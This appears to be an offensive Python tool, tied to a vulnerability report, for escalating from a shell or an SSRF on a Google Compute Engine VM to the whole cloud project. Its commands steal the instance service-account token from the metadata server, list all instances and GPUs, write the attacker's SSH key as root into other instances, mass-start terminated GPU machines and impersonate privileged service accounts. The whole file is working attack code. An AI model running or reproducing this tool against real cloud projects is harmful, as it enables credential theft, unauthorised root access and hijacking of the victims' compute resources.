#!/usr/bin/env python3
"""从 GCE 机器上的 shell（或 SSRF）放大到整个项目 —— VULN_REPORT §V2/V3 可执行版。

子命令:
  token   取实例 SA token（GCE VM 内直跑；或 --ssrf-url 走 SSRF）
  whoami  project / zone / instance / SA / scopes
  list    列项目全部实例（含 GPU 型号、状态）
  key     给指定实例追加 ssh-keys（自动取 fingerprint），落地 root
  start   批量拉起 TERMINATED 实例
  imp     冒充同项目高权 SA（iamcredentials.generateAccessToken）

典型链:
  python3 gcp_escalate.py token > t.json
  python3 gcp_escalate.py whoami --token-file t.json
  python3 gcp_escalate.py list   --token-file t.json --project P
  python3 gcp_escalate.py key    --token-file t.json --project P --zone Z --instance I --pubkey ~/.ssh/id_ed25519.pub
"""
import argparse, json, os, sys, urllib.parse, urllib.request, urllib.error

MD = "http://metadata.google.internal/computeMetadata/v1"
H = {"Metadata-Flavor": "Google"}


def http(url, method="GET", token=None, body=None, timeout=20, headers=None):
    hd = dict(headers or {})
    if token:
        hd["Authorization"] = "Bearer " + token
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        hd["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=hd, method=method)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            b = r.read().decode("utf-8", "ignore")
            return r.status, (json.loads(b) if b.strip().startswith(("{", "[")) else b)
    except urllib.error.HTTPError as e:
        b = e.read().decode("utf-8", "ignore")
        try:
            return e.code, json.loads(b)
        except Exception:
            return e.code, b
    except Exception as e:
        return 0, str(e)


def md(path):
    st, b = http(f"{MD}/{path}", headers=H)
    return b if st == 200 else None


def load_token(a):
    if a.token:
        return a.token
    if a.token_file:
        d = json.load(open(a.token_file))
        return d.get("access_token") or d.get("token") or d
    if a.ssrf_url:
        st, b = http(a.ssrf_url.replace("{url}", MD + "/instance/service-accounts/default/token"))
        return json.loads(b)["access_token"] if isinstance(b, str) else b["access_token"]
    b = md("instance/service-accounts/default/token")
    if isinstance(b, dict):
        return b["access_token"]
    sys.exit("取不到 metadata token（不在 GCE 内 / metadata 被遮）")


def cmd_token(a):
    print(json.dumps(md("instance/service-accounts/default/token"), indent=1))


def cmd_whoami(a):
    info = {
        "project": md("project/project-id"),
        "zone": (md("instance/zone") or "").rsplit("/", 1)[-1],
        "name": md("instance/name"),
        "hostname": md("instance/hostname"),
        "sa": md("instance/service-accounts/default/email"),
        "scopes": md("instance/service-accounts/default/scopes"),
    }
    print(json.dumps(info, indent=1))


def cmd_list(a):
    tok = a.token or load_token(a)
    pid = a.project or md("project/project-id")
    url = f"https://compute.googleapis.com/compute/v1/projects/{pid}/aggregated/instances?maxResults=500"
    if a.filter:
        url += "&filter=" + urllib.parse.quote(a.filter)
    st, d = http(url, token=tok)
    if st != 200:
        sys.exit(f"list {st}: {d}")
    gpu_total = 0
    for zone, pack in (d.get("items") or {}).items():
        for inst in pack.get("instances", []):
            gpus = [g["acceleratorType"].rsplit("/", 1)[-1] for g in inst.get("guestAccelerators", [])]
            gpu_total += sum(g["acceleratorCount"] for g in inst.get("guestAccelerators", []))
            print(f"{zone.rsplit('/',1)[-1]:18s} {inst['name']:35s} {inst['status']:12s} "
                  f"{','.join(gpus) or '-'}  {inst.get('machineType','').rsplit('/',1)[-1]}")
    print(f"[=] GPU 卡合计 {gpu_total}")


def cmd_key(a):
    tok = a.token or load_token(a)
    pid = a.project or md("project/project-id")
    base = f"https://compute.googleapis.com/compute/v1/projects/{pid}/zones/{a.zone}/instances/{a.instance}"
    st, inst = http(base, token=tok)
    if st != 200:
        sys.exit(f"get instance {st}: {inst}")
    fp = inst["metadata"]["fingerprint"]
    items = inst["metadata"].get("items", [])
    keys = next((i["value"] for i in items if i["key"] == "ssh-keys"), "")
    pub = open(a.pubkey).read().strip()
    newval = (keys + "\n" if keys else "") + f"{a.user}:{pub}"
    new_items = [i for i in items if i["key"] != "ssh-keys"] + [{"key": "ssh-keys", "value": newval}]
    st, r = http(base + "/setMetadata", method="POST", token=tok,
                 body={"fingerprint": fp, "items": new_items})
    print(st, json.dumps(r)[:400] if not isinstance(r, str) else r[:400])
    if st == 200:
        print(f"[+] ssh {a.user}@{a.ip or a.instance}:22 已写入；等 10-30s 生效")


def cmd_start(a):
    tok = a.token or load_token(a)
    pid = a.project
    st, d = http(f"https://compute.googleapis.com/compute/v1/projects/{pid}/aggregated/instances", token=tok)
    if st != 200:
        sys.exit(f"list {st}: {d}")
    n = 0
    for zone, pack in (d.get("items") or {}).items():
        for inst in pack.get("instances", []):
            if inst["status"] == "TERMINATED" and inst.get("guestAccelerators"):
                z = zone.rsplit("/", 1)[-1]
                st2, _ = http(f"https://compute.googleapis.com/compute/v1/projects/{pid}/zones/{z}/instances/{inst['name']}/start",
                              method="POST", token=tok)
                print(f"start {z}/{inst['name']} -> {st2}")
                n += 1
                if a.limit and n >= a.limit:
                    print(f"[=] 到 limit {a.limit} 停")
                    return
    print(f"[=] 触发 {n} 台")


def cmd_imp(a):
    tok = a.token or load_token(a)
    url = (f"https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/"
           f"{a.sa}:generateAccessToken")
    st, d = http(url, method="POST", token=tok,
                 body={"scope": ["https://www.googleapis.com/auth/cloud-platform"],
                       "lifetime": f"{a.lifetime}s"})
    print(st, json.dumps(d, indent=1)[:600])


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["token", "whoami", "list", "key", "start", "imp"])
    ap.add_argument("--token"); ap.add_argument("--token-file")
    ap.add_argument("--ssrf-url", help="含 {url} 占位的 SSRF 模板")
    ap.add_argument("--project"); ap.add_argument("--zone"); ap.add_argument("--instance")
    ap.add_argument("--filter"); ap.add_argument("--pubkey", default="~/.ssh/id_ed25519.pub")
    ap.add_argument("--user", default="root"); ap.add_argument("--ip")
    ap.add_argument("--sa"); ap.add_argument("--lifetime", default="3600")
    ap.add_argument("--limit", type=int, default=0)
    a = ap.parse_args()
    a.pubkey = os.path.expanduser(a.pubkey)
    {"token": cmd_token, "whoami": cmd_whoami, "list": cmd_list,
     "key": cmd_key, "start": cmd_start, "imp": cmd_imp}[a.cmd](a)


if __name__ == "__main__":
    main()
